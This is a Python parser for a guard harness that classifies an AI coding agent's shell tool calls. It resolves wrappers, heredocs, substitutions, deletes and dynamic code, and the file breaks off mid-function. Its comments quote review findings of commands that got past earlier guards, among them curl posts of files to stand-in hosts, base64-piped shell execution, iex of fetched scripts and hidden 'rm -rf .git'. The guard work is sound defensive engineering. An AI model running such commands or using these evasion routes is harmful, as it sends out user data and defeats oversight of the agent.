"""Parse one Claude Code tool call into typed, resolved descriptors.

The parser exists because the guards it replaces matched SUBSTRINGS of the whole
command text: ``rg -n "rm -rf .git" .claude/hooks`` was denied for naming the
thing it was searching for. Here the command is split into steps, every step is
resolved through its wrappers (``env``, ``sudo``, ``wsl -d X -u root --``,
``nsenter``, ``bash -c``, ``pwsh -Command``, ``cmd /c``), and the verdict is
taken from the RESOLVED argv only. Text that merely mentions a dangerous
pattern is data, never a verb.
"""

from __future__ import annotations

import base64
import binascii
import ipaddress
import os
import re
import shlex
from dataclasses import dataclass, replace
from pathlib import Path

SHELL_TOOLS = ("Bash", "PowerShell")
EDIT_TOOLS = ("Edit", "Write", "MultiEdit", "NotebookEdit")
READ_TOOLS = ("Read", "Glob", "Grep", "NotebookRead", "LS")

_ASSIGN = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
_DRIVE = re.compile(r"^[A-Za-z]:/")
_HEREDOC_HEAD = re.compile(r"<<-?\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\1")
#: Separators that end one step. A bare `&` backgrounds/joins two commands just as
#: `&&` does, but it is excluded from the ALTERNATION when it is part of `&&`, a
#: redirection (`2>&1`, `&>`, `>&2`, `<&3`) or a pipe-with-stderr (`|&`). Without
#: this `true & rm -rf .git` was one step whose verb was `true`.
_STEP_SPLIT = re.compile(
    r"\s*(?:&&|\|\||\|&|;|\n|\||(?<![&>|<])&(?![&>]))\s*")
_LEAD_WORDS = {"do", "then", "else", "elif", "fi", "done", "esac"}
_WRAP_PREFIX = {"sudo", "doas", "time", "nohup", "setsid", "command", "exec", "builtin", "stdbuf"}
_SHELLS = {"bash", "sh", "zsh", "dash", "ksh", "fish", "busybox"}
_SHELLS_PS = {"pwsh", "powershell", "powershell_ise"}
#: Builtins that run their arguments as code.
_EVALUATORS = {"eval", "iex", "invoke-expression"}
#: A heredoc fed to one of these is CODE (stdin is a script), not data.
_INTERPRETERS = _SHELLS | _SHELLS_PS | {
    "python", "python3", "python2", "py", "node", "nodejs", "deno", "bun", "perl",
    "ruby", "php", "rscript", "lua",
}
#: A redirection into one of these writes nothing a guard should judge.
_DEV_TARGETS = {"/dev/null", "/dev/stdout", "/dev/stderr", "/dev/tty", "/dev/zero",
                "nul", "con", "$null", "%null%"}
#: Recursion guard for wrappers that run another command (`find -exec`, `xargs`,
#: `podman exec`): a self-referential command must not loop forever.
_MAX_DEPTH = 8

DEFAULTS: dict = {
    "owner_stores": ["~/.aither/decisions", "~/.aither/harness_tokens.json",
                     "C:/ProgramData/Aither"],
    "shared_delete_roots": ["%TEMP%", "~/.aither", "~/.claude", "D:/wt",
                            "C:/ProgramData/Aither"],
    "shared_roots": [],
    "protected_branches": ["develop", "main", "master", "staging"],
}

_READ_BINS = {
    "cat", "bat", "less", "more", "head", "tail", "wc", "file", "stat", "du", "df", "tree",
    "ls", "dir", "pwd", "echo", "printf", "which", "where", "whoami", "date", "uname",
    "hostname", "rg", "grep", "egrep", "fgrep", "ag", "ack", "awk", "sort", "uniq", "cut",
    "tr", "jq", "diff", "cmp", "md5sum", "sha256sum", "sha1sum", "base64", "nl", "od",
    "xxd", "column", "ps", "netstat", "ss", "lsof", "pgrep", "printenv", "id", "groups",
    "get-process", "tasklist", "pslist",
}
_GIT_READ = {"log", "show", "diff", "status", "fetch", "blame", "rev-parse", "ls-files",
             "describe", "reflog", "remote", "tag", "config", "shortlog", "show-ref"}
_GIT_RAW = {"merge": "git.merge", "rebase": "git.rebase", "pull": "git.pull",
            "stash": "git.stash", "clean": "git.clean", "reset": "git.reset",
            "checkout": "git.checkout", "worktree": "git.worktree",
            "restore": "git.restore", "switch": "git.switch"}
#: `git` global options that take a value and must be skipped before the subcommand.
_GIT_GLOBAL_VAL = {"-C", "-c", "--git-dir", "--work-tree", "--exec-path", "--namespace",
                   "--super-prefix"}
#: `git` global options that take no value.
_GIT_GLOBAL_FLAG = {"--no-pager", "--bare", "--paginate", "-p", "-P", "--no-replace-objects",
                    "--literal-pathspecs", "--glob-pathspecs", "--noglob-pathspecs",
                    "--icase-pathspecs", "--no-optional-locks", "--no-advice"}
_PODMAN_READ = {"ps", "logs", "inspect", "port", "images", "version", "info", "history",
                "top", "stats", "events", "diff", "healthcheck"}
_PODMAN_NOUN_READ = {"ls", "list", "inspect", "df", "info", "show", "ps", "logs"}
#: `podman exec` has no read/write meaning of its own: it is a wrapper over the
#: command it runs, so that command is classified and the wrapper adds nothing.
_PODMAN_NOUNS = {"volume", "network", "image", "container", "pod", "secret", "machine",
                 "system", "context", "buildx"}
_SYSTEMCTL_READ = {"status", "show", "is-active", "is-enabled", "is-failed", "list-units",
                   "list-unit-files", "cat", "list-timers", "list-sockets", "help"}
_SYSTEMCTL_MUT = {"stop", "disable", "mask", "edit", "restart", "daemon-reload",
                  "enable", "start", "kill", "reload", "unmask", "reset-failed"}
_PORT_LOOKUP = re.compile(r"(?i)\b(netstat|lsof|ss|get-nettcpconnection)\b")
_PROC_LOOKUP = {"ps", "pgrep", "get-process", "tasklist", "pslist"}


@dataclass(frozen=True)
class Step:
    """One resolved command step."""

    cls: str
    raw: str
    argv: tuple[str, ...] = ()
    descriptor: str = ""
    target: str = ""
    resolved: str = ""
    cwd: str = ""
    kind: str = ""
    path_cls: str = ""
    flags: tuple[str, ...] = ()
    assignments: tuple[tuple[str, str], ...] = ()
    selector: str = ""
    selector_literal: bool = True
    recursive: bool = False
    force: bool = False
    glob: bool = False
    #: A delete target carried a variable we could not expand, so the real path is
    #: unknown (the delete analogue of an unresolvable `cd`).
    ambiguous_var: bool = False


@dataclass(frozen=True)
class Parsed:
    tool: str
    command: str
    argv0: str
    steps: tuple[Step, ...] = ()
    descriptors: tuple[str, ...] = ()
    classes: tuple[str, ...] = ()
    error: str = ""


def _base(argv0: str) -> str:
    b = argv0.replace("\\", "/").rsplit("/", 1)[-1].lower()
    return b[:-4] if b.endswith(".exe") else b


def _is_abs(p: str) -> bool:
    return p.startswith("/") or bool(_DRIVE.match(p))


def _norm(p: str) -> str:
    p = p.replace("\\", "/")
    if _DRIVE.match(p):
        drive, rest = p[:2].upper(), p[2:]
        out: list[str] = []
        for part in rest.split("/"):
            if part in ("", "."):
                continue
            if part == "..":
                if out:
                    out.pop()
            else:
                out.append(part)
        return drive + "/" + "/".join(out)
    absolute = p.startswith("/")
    out = []
    for part in p.split("/"):
        if part in ("", "."):
            continue
        if part == "..":
            if out:
                out.pop()
        else:
            out.append(part)
    joined = "/".join(out)
    return "/" + joined if absolute else joined


def _home() -> str:
    return str(Path.home()).replace("\\", "/")


def _env_temp() -> str:
    return (os.environ.get("TEMP") or os.environ.get("TMP") or "/tmp").replace("\\", "/")


def expand_root(root: str) -> str:
    """Expand ``~`` and the TEMP markers in a configured root."""
    low = root.lower()
    home = _home()
    if low.startswith(("$temp", "${temp}", "%temp%", "$env:temp", "$env:tmp", "%tmp%", "$tmp")):
        for marker in ("$env:temp", "$env:tmp", "$temp", "${temp}", "%temp%", "%tmp%", "$tmp"):
            if low.startswith(marker):
                return _norm(_env_temp() + root[len(marker):])
    if root == "~" or root.startswith("~/"):
        return _norm(home + root[1:])
    return _norm(root)


def expand_path(p: str, cwd: str) -> str:
    """Resolve a shell path token against cwd, the home dir and TEMP."""
    low = p.lower()
    home = _home()
    temp = _env_temp()
    for marker in ("$env:temp", "$env:tmp", "$temp", "${temp}", "%temp%", "%tmp%", "$tmp"):
        if low.startswith(marker):
            return _norm(temp + p[len(marker):])
    if low.startswith(("$home", "${home}")):
        cut = len("${home}") if low.startswith("${home}") else len("$home")
        return _norm(home + p[cut:])
    if low.startswith(("$pwd", "${pwd}", "%cd%")):
        cut = len("${pwd}") if low.startswith("${pwd}") else len("$pwd")
        if low.startswith("%cd%"):
            cut = len("%cd%")
        return _norm(cwd + p[cut:])
    if p == "~" or p.startswith("~/"):
        return _norm(home + p[1:])
    if _is_abs(p):
        return _norm(p)
    return _norm(cwd.replace("\\", "/") + "/" + p)


def _under(path: str, root: str) -> bool:
    p = path.replace("\\", "/").lower().rstrip("/")
    r = root.replace("\\", "/").lower().rstrip("/")
    return bool(r) and (p == r or p.startswith(r + "/"))


def _has_var(s: str) -> bool:
    return "$" in s or "%" in s or "`" in s


_KNOWN_MARKERS = ("$env:temp", "$env:tmp", "$temp", "${temp}", "%temp%", "%tmp%", "$tmp",
                  "$home", "${home}", "$pwd", "${pwd}", "%cd%", "~")


def _has_unresolved_var(s: str) -> bool:
    """True when `s` carries a variable none of the recognised markers expand.

    `"$T"/*` looks like a path under cwd once naively resolved, but `$T` is an
    assignment from an earlier step this parser never carried forward, so the
    real target is unknown and a recursive delete of it must not be judged safe.
    """
    if not _has_var(s):
        return False
    stripped = s.lower()
    for marker in _KNOWN_MARKERS:
        stripped = stripped.replace(marker, "")
    return "$" in stripped or "%" in stripped or "`" in stripped


def _is_device_target(target: str) -> bool:
    return target.strip().lower().replace("\\", "/") in _DEV_TARGETS


def _is_code_heredoc(text: str, op_index: int) -> str:
    """The interpreter the heredoc at `op_index` is stdin to (`python`, `bash`), or ""
    when the body is data."""
    head = text[:op_index]
    masked = _mask_quotes(head)
    start = 0
    for found in _STEP_SPLIT.finditer(masked):
        start = found.end()
    segment = head[start:].strip()
    if not segment:
        return ""
    tokens = _split_tokens(segment, False)
    _inner_argv, inner, _env = _resolve_wrappers(tokens)
    if inner is not None:
        return ""  # `bash -c '…'`: the quoted body is the script, not a heredoc
    program = _program_word(tokens)
    return program if program in _INTERPRETERS else ""


_SUDO_VAL_FLAGS = frozenset({
    "-u", "-g", "-C", "-h", "-p", "-r", "-t", "-T", "-U", "-D",
    "--user", "--group", "--host", "--prompt", "--chdir", "--close-from",
})
_DOAS_VAL_FLAGS = frozenset({"-u", "-C"})
_STDBUF_VAL_FLAGS = frozenset({"-i", "-o", "-e", "--input", "--output", "--error"})
_TIMEOUT_VAL_FLAGS = frozenset({"-k", "-s", "--kill-after", "--signal"})
_NICE_VAL_FLAGS = frozenset({"-n", "--adjustment"})


def _skip_wrapper_args(base: str, tokens: list[str], i: int) -> tuple[int, list[tuple[str, str]]]:
    """Advance `i` past wrapper flags (and duration for `timeout`), returning `(new_i, assigns)`."""
    n = len(tokens)
    assigns: list[tuple[str, str]] = []
    if base == "env":
        while i < n and (tokens[i].startswith("-") or _ASSIGN.match(tokens[i])):
            if tokens[i] == "--":
                i += 1
                break
            if tokens[i] in ("-u", "--unset", "-C", "--chdir") and i + 1 < n:
                i += 2
            elif _ASSIGN.match(tokens[i]):
                name, _, val = tokens[i].partition("=")
                assigns.append((name, val))
                i += 1
            else:
                i += 1
        return i, assigns
    if base == "sudo":
        while i < n and (tokens[i].startswith("-") or _ASSIGN.match(tokens[i])):
            if tokens[i] == "--":
                i += 1
                break
            if tokens[i] in _SUDO_VAL_FLAGS and i + 1 < n:
                i += 2
            elif _ASSIGN.match(tokens[i]):
                name, _, val = tokens[i].partition("=")
                assigns.append((name, val))
                i += 1
            else:
                i += 1
        return i, assigns
    if base == "doas":
        while i < n and tokens[i].startswith("-"):
            if tokens[i] == "--":
                i += 1
                break
            if tokens[i] in _DOAS_VAL_FLAGS and i + 1 < n:
                i += 2
            else:
                i += 1
        return i, assigns
    if base == "stdbuf":
        while i < n and tokens[i].startswith("-"):
            if tokens[i] == "--":
                i += 1
                break
            if tokens[i] in _STDBUF_VAL_FLAGS and i + 1 < n:
                i += 2
            else:
                i += 1
        return i, assigns
    if base == "timeout":
        while i < n and tokens[i].startswith("-"):
            if tokens[i] == "--":
                i += 1
                break
            if tokens[i] in _TIMEOUT_VAL_FLAGS and i + 1 < n:
                i += 2
            else:
                i += 1
        if i < n:
            i += 1  # duration operand (e.g. 30, 10s, 5m)
        return i, assigns
    if base == "nice":
        while i < n and tokens[i].startswith("-"):
            if tokens[i] == "--":
                i += 1
                break
            if tokens[i] in _NICE_VAL_FLAGS and i + 1 < n:
                i += 2
            else:
                i += 1
        return i, assigns
    while i < n and tokens[i].startswith("-"):
        if tokens[i] == "--":
            i += 1
            break
        i += 1
    return i, assigns


def _program_at(tokens: list[str]) -> tuple[str, int]:
    """(program, its index): the program a command line runs, past assignments and
    `sudo`/`env`/`timeout`/`nice` wrappers; ("", len) when there is none."""
    i, n = 0, len(tokens)
    while i < n:
        token = tokens[i]
        if _ASSIGN.match(token):
            i += 1
            continue
        base = _base(token)
        if base in ("env", "timeout", "nice") or base in _WRAP_PREFIX:
            i, _ = _skip_wrapper_args(base, tokens, i + 1)
            continue
        return base, i
    return "", n


def _program_word(tokens: list[str]) -> str:
    """The program a command line runs, past assignments and `sudo`/`env` wrappers."""
    return _program_at(tokens)[0]


def _decode_ps(blob: str) -> str:
    """The script a PowerShell `-EncodedCommand` carries (base64 of UTF-16LE), or a
    marker that reads as dynamic code when it does not decode."""
    try:
        return base64.b64decode(blob.strip("'\""), validate=True).decode("utf-16-le")
    except (binascii.Error, ValueError, UnicodeDecodeError):
        return "$undecodable"


#: Per interpreter: the flags after which its next word is CODE or a module, so it
#: does not read its program from stdin.
_INLINE_BY = {
    **{k: ("-c", "-m") for k in ("python", "python3", "python2", "py")},
    **{k: ("-e", "-p", "--eval", "--print") for k in ("node", "nodejs", "bun")},
    "deno": ("eval", "run"), "perl": ("-e", "-E"), "ruby": ("-e",), "php": ("-r",),
    "lua": ("-e",), "rscript": ("-e",),
}
_PS_INLINE = ("-command", "-c", "-encodedcommand", "-ec", "-e", "-file", "-f")


def _reads_stdin_code(tokens: list[str]) -> bool:
    """True when this command runs its standard input as code: a shell with no script
    and no -c (or with -s), an interpreter with no script and no inline code (or `-`),
    `iex` with nothing. Only asked of a step a pipe feeds (fourth review, 2026-11-24:
    `echo <base64> | base64 -d | bash` ran a hidden POST and read as allowed)."""
    prog, at = _program_at(tokens)
    rest = tokens[at + 1:]
    low = [t.lower() for t in rest]
    if prog in _EVALUATORS:
        return not rest
    if prog in _SHELLS:
        i = 0
        while i < len(rest):
            t = rest[i]
            if t in ("-s", "--"):
                return True
            if t in ("-o", "+o", "-O", "+O"):
                i += 2
                continue
            if t.startswith(("-", "+")):
                if not t.startswith("--") and "c" in t[1:]:
                    return False
                i += 1
                continue
            return False  # a script file
        return True
    if prog in _SHELLS_PS:
        for j, t in enumerate(low):
            if t in _PS_INLINE:
                return j + 1 < len(rest) and rest[j + 1] == "-"
        return not [t for t in rest if not t.startswith("-")]
    inline = _INLINE_BY.get(prog)
    if inline is None or any(t in inline for t in low):
        return False
    positional = [t for t in rest if not t.startswith("-") or t == "-"]
    return not positional or positional[0] == "-"


#: Tools whose ONLY output is shell setup for this machine (`eval "$(ssh-agent -s)"`,
#: `eval "$(conda shell.bash hook)"`): the eval runs what the tool prints, so the
#: tool itself is what is judged (fifth review, 2026-11-24: these read as sends).
_LOCAL_EMITTERS = frozenset({
    "ssh-agent", "conda", "micromamba", "mamba", "direnv", "brew", "pyenv", "rbenv",
    "nodenv", "goenv", "jenv", "fnm", "zoxide", "starship", "mise", "rtx", "opam",
    "dircolors", "keychain", "gpg-agent", "luarocks", "atuin", "pixi", "rustup"})


def _emitter_body(code: str) -> str | None:
    """The command inside `$( ... )` when `code` is exactly that and its program is a
    known local emitter; None otherwise."""
    s = str(code or "").strip()
    if not (s.startswith("$(") and s.endswith(")")):
        return None
    body, end = _balanced(s, 2)
    if body is None or end != len(s):
        return None
    prog = _program_word(_split_tokens(_strip_noise(body), False))
    return body if prog in _LOCAL_EMITTERS else None


_PS_SINGLE_QUOTED_CMD = re.compile(
    r"(?i)(?:^|\s)(?:-command|-c|/c)\s+'[^']*'\s*$"
)


def _dynamic_code(code: str, evaluator: str, *, single_quoted: bool = False,
                  outer_ps: bool = False) -> bool:
    """True when the code a shell or evaluator is handed is built at run time:
    `bash -c "$X"`, `eval "$(... | base64 -d)"`, `iex (irm https://x)`.

    For `iex`/`Invoke-Expression`, an expression (`(...)`, `[Type]::...`, `& ...`)
    computes the string to run, so the code is hidden. For `powershell -c` /
    `pwsh -Command`, the argument IS the literal PowerShell script that
    `_steps_from_text(..., inner_ps=True)` parses next — so `[math]::Round(...)`,
    `(Get-Process ...)` and single-quoted `$a = ...` scripts are judged directly
    instead of tripping false G5 cards (2026-11-30: d-rx8z, d-dbvq, d-azg6)."""
    s = str(code or "").strip()
    if not s:
        return False
    if evaluator in _SHELLS_PS:
        if s[0] == "`":
            return True
        if s[0] == "$":
            if (outer_ps or single_quoted) and _PS_ASSIGN_HEAD.match(s):
                return False
            return True
        if s[0] in "&.":
            rest = s[1:].lstrip()
            return bool(rest) and rest[0] in "$(`["
        if s[0] == "@":
            return not s.startswith(("@'", '@"'))
        return False
    if s[0] in "$`":
        return True
    if evaluator in _EVALUATORS - {"eval"}:
        return s[0] in "(@[&."
    return False


def _redirect_targets(text: str) -> list[str]:
    """Every file a shell redirection (`>`, `>>`, `&>`) writes, in order."""
    out: list[str] = []
    i, n, quote = 0, len(text), ""
    while i < n:
        ch = text[i]
        if quote:
            if ch == "\\" and quote == '"':
                i += 2
                continue
            if ch == quote:
                quote = ""
            i += 1
            continue
        if ch in "'\"":
            quote = ch
            i += 1
            continue
        if ch != ">":
            i += 1
            continue
        j = i + 1
        if j < n and text[j] == ">":
            j += 1
        if j < n and text[j] == "&":
            j += 1
            k = j
            while k < n and text[k].isdigit():
                k += 1
            if k > j:  # `2>&1`, `>&2`: a descriptor copy, not a file
                i = k
                continue
        while j < n and text[j] in " \t":
            j += 1
        if j < n and text[j] in "'\"":
            q = text[j]
            k = j + 1
            while k < n and text[k] != q:
                if text[k] == "\\" and q == '"':
                    k += 1
                k += 1
            target = text[j + 1:k]
            j = k + 1
        else:
            k = j
            while k < n and text[k] not in " \t\r\n;&|<>()":
                k += 1
            target = text[j:k]
        if target and not _is_device_target(target) and not target.startswith("&"):
            out.append(target)
        i = max(j, i + 1)
    return out


def _tee_targets(args: list[str]) -> list[str]:
    out = []
    for a in args:
        if a.startswith("-"):
            continue
        if not _is_device_target(a):
            out.append(a)
    return out


def _sed_files(args: list[str]) -> list[str]:
    """The file arguments of sed: everything after the script (or every non-flag
    argument when `-e`/`-f` supplies the script explicitly)."""
    files: list[str] = []
    explicit = False
    i, n = 0, len(args)
    while i < n:
        token = args[i]
        if token in ("-e", "--expression", "-f", "--file"):
            explicit = True
            i += 2
            continue
        if token.startswith(("--expression=", "--file=")):
            explicit = True
            i += 1
            continue
        if token.startswith("-"):
            i += 1
            continue
        files.append(token)
        i += 1
    if explicit:
        return files
    return files[1:] if files else []


def _edit_step(target: str, raw: str, cwd: str, config: dict | None,
               assignments: list[tuple[str, str]]) -> Step:
    cls, resolved = classify_path(target, cwd, config)
    return Step(cls="fs.edit", raw=raw, argv=("edit", target), cwd=cwd,
                descriptor=f"fs:edit:{cls}", target=target, resolved=resolved,
                path_cls=cls, assignments=tuple(assignments))


_DELETE_BINS = frozenset({"rm", "rmdir", "unlink", "del", "erase", "rd", "ri", "remove-item"})


def _rm_flags_and_targets(args: list[str]) -> tuple[bool, bool, list[str], tuple[str, ...]]:
    """Parse recursive/force flags and EVERY target operand for rm/remove-item."""
    recursive = False
    force = False
    targets: list[str] = []
    low_args = [a.lower() for a in args]
    after_dd = False
    for a, la in zip(args, low_args, strict=True):
        if not after_dd and a == "--":
            after_dd = True
            continue
        if not after_dd and a.startswith("-") and a != "-":
            if la in ("-r", "-rf", "-fr", "-recurse", "--recursive") or (
                not la.startswith("--") and "r" in la[1:]
            ):
                recursive = True
            if la in ("-f", "-force", "--force", "-rf", "-fr", "/f") or (
                not la.startswith("--") and "f" in la[1:]
            ):
                force = True
            continue
        if not after_dd and la.startswith("/") and len(la) == 2 and la in ("/f", "/s", "/q"):
            if la == "/f":
                force = True
            if la == "/s":
                recursive = True
            continue
        targets.append(a)
    return recursive, force, targets, tuple(low_args)


def _delete_step(
    target: str,
    raw: str,
    argv: list[str],
    cwd: str,
    config: dict | None,
    assignments: list[tuple[str, str]],
    *,
    recursive: bool,
    force: bool,
    flags: tuple[str, ...],
) -> Step:
    resolved = expand_path(target, cwd) if target else ""
    path_cls = _delete_class(resolved, cwd, config) if resolved else "path"
    return _make(
        "fs.delete",
        raw,
        argv,
        cwd,
        f"fs:delete:{path_cls}",
        target=target,
        resolved=resolved,
        recursive=recursive,
        force=force,
        glob=("*" in target or "?" in target),
        path_cls=path_cls,
        flags=flags,
        ambiguous_var=_has_unresolved_var(target),
        assignments=tuple(assignments),
    )


def _extra_edits(argv: list[str], raw: str, cwd: str, config: dict | None,
                 assignments: list[tuple[str, str]]) -> list[Step]:
    """fs.edit and fs.delete steps beyond the primary one `_classify` already produced.

    `tee` writes every target; `sed -i` with several files writes each; `rm` deletes
    every operand (otherwise `rm -rf .git /tmp/harmless` hides `.git` in arg 1).
    The first target is the primary step, so only the remainder is returned here.
    """
    base = _base(argv[0]) if argv else ""
    if base == "tee":
        targets = _tee_targets(argv[1:])[1:]
        return [_edit_step(t, raw, cwd, config, assignments) for t in targets]
    if base == "sed":
        in_place = any(
            a == "-i" or a.startswith("-i") or a.startswith("--in-place")
            for a in (x.lower() for x in argv[1:])
        )
        if not in_place:
            return []
        targets = _sed_files(argv[1:])[1:]
        return [_edit_step(t, raw, cwd, config, assignments) for t in targets]
    if base in _DELETE_BINS:
        recursive, force, targets, flags = _rm_flags_and_targets(argv[1:])
        return [
            _delete_step(
                t, raw, argv, cwd, config, assignments,
                recursive=recursive, force=force, flags=flags,
            )
            for t in targets[1:]
        ]
    return []


def _split_tokens(text: str, powershell: bool) -> list[str]:
    if powershell:
        lex = shlex.shlex(text, posix=False)
        lex.whitespace_split = True
        lex.commenters = ""
        try:
            toks = list(lex)
        except ValueError:
            toks = text.split()
        out = []
        for t in toks:
            if len(t) >= 2 and t[0] == t[-1] and t[0] in "'\"":
                t = t[1:-1]
            out.append(t)
        return out
    # A substitution is part of ONE shell word, but shlex splits it on its spaces:
    # `r=$(cd "$D" && timeout 200 python ...)` read as the assignment `r=$(cd` plus a
    # command whose program was `$D`, a dynamic program the classifier must treat as a
    # possible send (2026-11-24: a false G5 card for a local test loop). Each span is held
    # as one placeholder while shlex splits, then restored verbatim.
    spans = _subst_spans(text)
    if spans:
        nonce = 0
        while "__awgovsub%d_" % nonce in text:
            nonce += 1
        holders = ["__awgovsub%d_%d__" % (nonce, k) for k in range(len(spans))]
        parts, last = [], 0
        for holder, (start, end) in zip(holders, spans):
            parts.append(text[last:start])
            parts.append(holder)
            last = end
        parts.append(text[last:])
        try:
            words = shlex.split("".join(parts))
        except ValueError:
            return text.split()
        out = []
        for word in words:
            for holder, (start, end) in zip(holders, spans):
                if holder in word:
                    word = word.replace(holder, text[start:end])
            out.append(word)
        return out
    try:
        return shlex.split(text)
    except ValueError:
        return text.split()


def _mask_quotes(command: str) -> str:
    """Quoted spans become '_' so a separator or verb inside a string is data."""
    masked = list(command)
    quote = ""
    i = 0
    while i < len(masked):
        ch = command[i]
        if quote:
            if ch == "\\" and quote == '"' and i + 1 < len(masked):
                masked[i] = masked[i + 1] = "_"
                i += 2
                continue
            if ch == quote:
                quote = ""
            masked[i] = "_"
        elif ch in "'\"":
            quote = ch
            masked[i] = "_"
        i += 1
    return "".join(masked)


def split_steps(command: str) -> list[str]:
    """Split a compound command on unquoted separators, keeping arguments."""
    steps, start = [], 0
    masked = _mask_quotes(command)
    for found in _STEP_SPLIT.finditer(masked):
        steps.append(command[start:found.start()])
        start = found.end()
    steps.append(command[start:])
    return [s for s in steps if s.strip()]


def _step_spans(text: str, masked: str) -> list[tuple[int, int]]:
    """Separator spans taken from `masked`, sliced out of `text`.

    Same length by construction, so a span keeps the ORIGINAL quoting: masking
    is only for finding separators, never for reading an argument.
    """
    spans: list[tuple[int, int]] = []
    start = 0
    for found in _STEP_SPLIT.finditer(masked):
        spans.append((start, found.start()))
        start = found.end()
    spans.append((start, len(masked)))
    return [(a, b) for a, b in spans if text[a:b].strip()]


def _mask_heredocs(text: str) -> tuple[str, list[tuple[str, str]]]:
    """Blank heredoc BODIES, returning the ones that are CODE with the interpreter
    they feed: [(body, "python"), (body, "bash"), ...].

    A body redirected into a file (`cat > run.sh <<'EOF'`) is data and stays
    masked. A body fed to a shell or interpreter as STDIN (`bash <<'EOF'`) is a
    script this call runs, so its text is returned for the caller to judge at the
    top level — masking it would hide a delete behind `bash`.
    Same length, newlines kept, so step spans still index the original text.
    """
    out = list(text)
    code_bodies: list[tuple[str, str]] = []
    i, n, quote = 0, len(text), ""
    while i < n:
        ch = text[i]
        if quote:
            if ch == "\\" and quote == '"' and i + 1 < n:
                i += 2
                continue
            if ch == quote:
                quote = ""
            i += 1
            continue
        if ch in "'\"":
            quote = ch
            i += 1
            continue
        if text.startswith("<<", i) and not text.startswith("<<<", i):
            match = _HEREDOC_HEAD.match(text, i)
            if match and match.group(2):
                word = match.group(2)
                is_code = _is_code_heredoc(text, i)
                newline = text.find("\n", match.end())
                if newline < 0:
                    break
                j = newline + 1
                while j < n:
                    line_end = text.find("\n", j)
                    line = text[j:line_end] if line_end >= 0 else text[j:]
                    if line.strip() == word:
                        stop = line_end if line_end >= 0 else n
                        if is_code:
                            code_bodies.append((text[newline + 1:stop], is_code))
                        for k in range(newline + 1, stop):
                            if out[k] != "\n":
                                out[k] = "_"
                        i = (line_end + 1) if line_end >= 0 else n
                        break
                    if line_end < 0:
                        if is_code:
                            code_bodies.append((text[newline + 1:n], is_code))
                        for k in range(newline + 1, n):
                            if out[k] != "\n":
                                out[k] = "_"
                        i = n
                        break
                    j = line_end + 1
                continue
        i += 1
    return "".join(out), code_bodies


def _balanced(text: str, start: int) -> tuple[str | None, int]:
    depth, i, quote = 1, start, ""
    while i < len(text):
        ch = text[i]
        if quote:
            if ch == "\\" and quote == '"':
                i += 2
                continue
            if ch == quote:
                quote = ""
            i += 1
            continue
        if ch in "'\"":
            quote = ch
        elif ch == "(":
            depth += 1
        elif ch == ")":
            depth -= 1
            if depth == 0:
                return text[start:i], i + 1
        i += 1
    return None, len(text)


def _substitutions(command: str) -> list[str]:
    """Inner command strings of every ``$(...)`` and backtick substitution."""
    out: list[str] = []
    i, n, quote = 0, len(command), ""
    while i < n:
        ch = command[i]
        if quote == "'":
            if ch == "'":
                quote = ""
            i += 1
            continue
        if quote == '"':
            if ch == "\\":
                i += 2
                continue
            if ch == '"':
                quote = ""
                i += 1
                continue
            if command.startswith("$((", i):
                body, end = _balanced(command, i + 3)
                if body is not None and end < n and command[end] == ")":
                    out.extend(_substitutions(body))
                    i = end + 1
                    continue
            if command.startswith("$(", i):
                body, end = _balanced(command, i + 2)
                if body is not None:
                    out.append(body)
                    i = end
                    continue
            i += 1
            continue
        if ch in "'\"":
            quote = ch
            i += 1
            continue
        if ch == "\\":
            i += 2
            continue
        # Arithmetic expansion `$(( ... ))` computes a number, not a command
        # (2026-11-30: d-b8cr misparsed `freed $(( (a-$(cat ...))/1024 ))` as
        # dynamic code). Any nested `$(cmd)` inside is still extracted and judged.
        if command.startswith("$((", i):
            body, end = _balanced(command, i + 3)
            if body is not None and end < n and command[end] == ")":
                out.extend(_substitutions(body))
                i = end + 1
                continue
        # `<(cmd)` / `>(cmd)` run cmd just as `$(cmd)` does (fourth review, 2026-11-24:
        # `cat <(curl -X POST https://x -d @f)` was never judged).
        if command.startswith(("$(", "<(", ">("), i):
            body, end = _balanced(command, i + 2)
            if body is not None:
                out.append(body)
                i = end
                continue
        if ch == "`":
            end = command.find("`", i + 1)
            if end > i + 1:
                out.append(command[i + 1:end])
                i = end + 1
                continue
        i += 1
    return out


def _subst_spans(command: str) -> list[tuple[int, int]]:
    """[start, end) of every top-level substitution: `$(...)` outside single quotes, and
    `<(...)`, `>(...)` and backticks outside any quote."""
    spans: list[tuple[int, int]] = []
    i, n, quote = 0, len(command), ""
    while i < n:
        ch = command[i]
        if quote == "'":
            if ch == "'":
                quote = ""
            i += 1
            continue
        if quote == '"':
            if ch == "\\":
                i += 2
                continue
            if ch == '"':
                quote = ""
                i += 1
                continue
            if command.startswith("$((", i):
                body, end = _balanced(command, i + 3)
                if body is not None and end < n and command[end] == ")":
                    spans.append((i, end + 1))
                    i = end + 1
                    continue
            if command.startswith("$(", i):
                body, end = _balanced(command, i + 2)
                if body is not None:
                    spans.append((i, end))
                    i = end
                    continue
            i += 1
            continue
        if ch in "'\"":
            quote = ch
            i += 1
            continue
        if ch == "\\":
            i += 2
            continue
        if command.startswith("$((", i):
            body, end = _balanced(command, i + 3)
            if body is not None and end < n and command[end] == ")":
                spans.append((i, end + 1))
                i = end + 1
                continue
        if command.startswith(("$(", "<(", ">("), i):
            body, end = _balanced(command, i + 2)
            if body is not None:
                spans.append((i, end))
                i = end
                continue
        if ch == "`":
            end = command.find("`", i + 1)
            if end > i + 1:
                spans.append((i, end + 1))
                i = end + 1
                continue
        i += 1
    return spans


def _mask_substitutions(command: str) -> str:
    """Replace substitution bodies with '_' so their pipes do not split steps."""
    out = list(command)
    for start, end in _subst_spans(command):
        for k in range(start, end):
            if out[k] != "\n":
                out[k] = "_"
    return "".join(out)


#: A function definition's header. Its body is commands this call defines and can
#: run, so it is judged like any other: measured 2026-11-24, `f(){ curl -d @f
#: https://outside; }; f` read as `exec:f(){` and was ALLOWED, in all three syntaxes.
_FUNC_HEAD = re.compile(r"^(?:function\s+[A-Za-z_][\w.:-]*(?:\s*\(\s*\))?"
                        r"|[A-Za-z_][\w.:-]*\s*\(\s*\))\s*")


def _strip_noise(text: str) -> str:
    s = text.strip()
    while True:
        trimmed = s.lstrip(" \t()};!&|")
        # `{ cmd; }` opens a group, but `{curl,-d,@f,https://x}` is brace expansion:
        # bash needs a blank after a group's `{` (fourth review, 2026-11-24).
        if trimmed.startswith("{") and (len(trimmed) == 1 or trimmed[1] in " \t\r\n"):
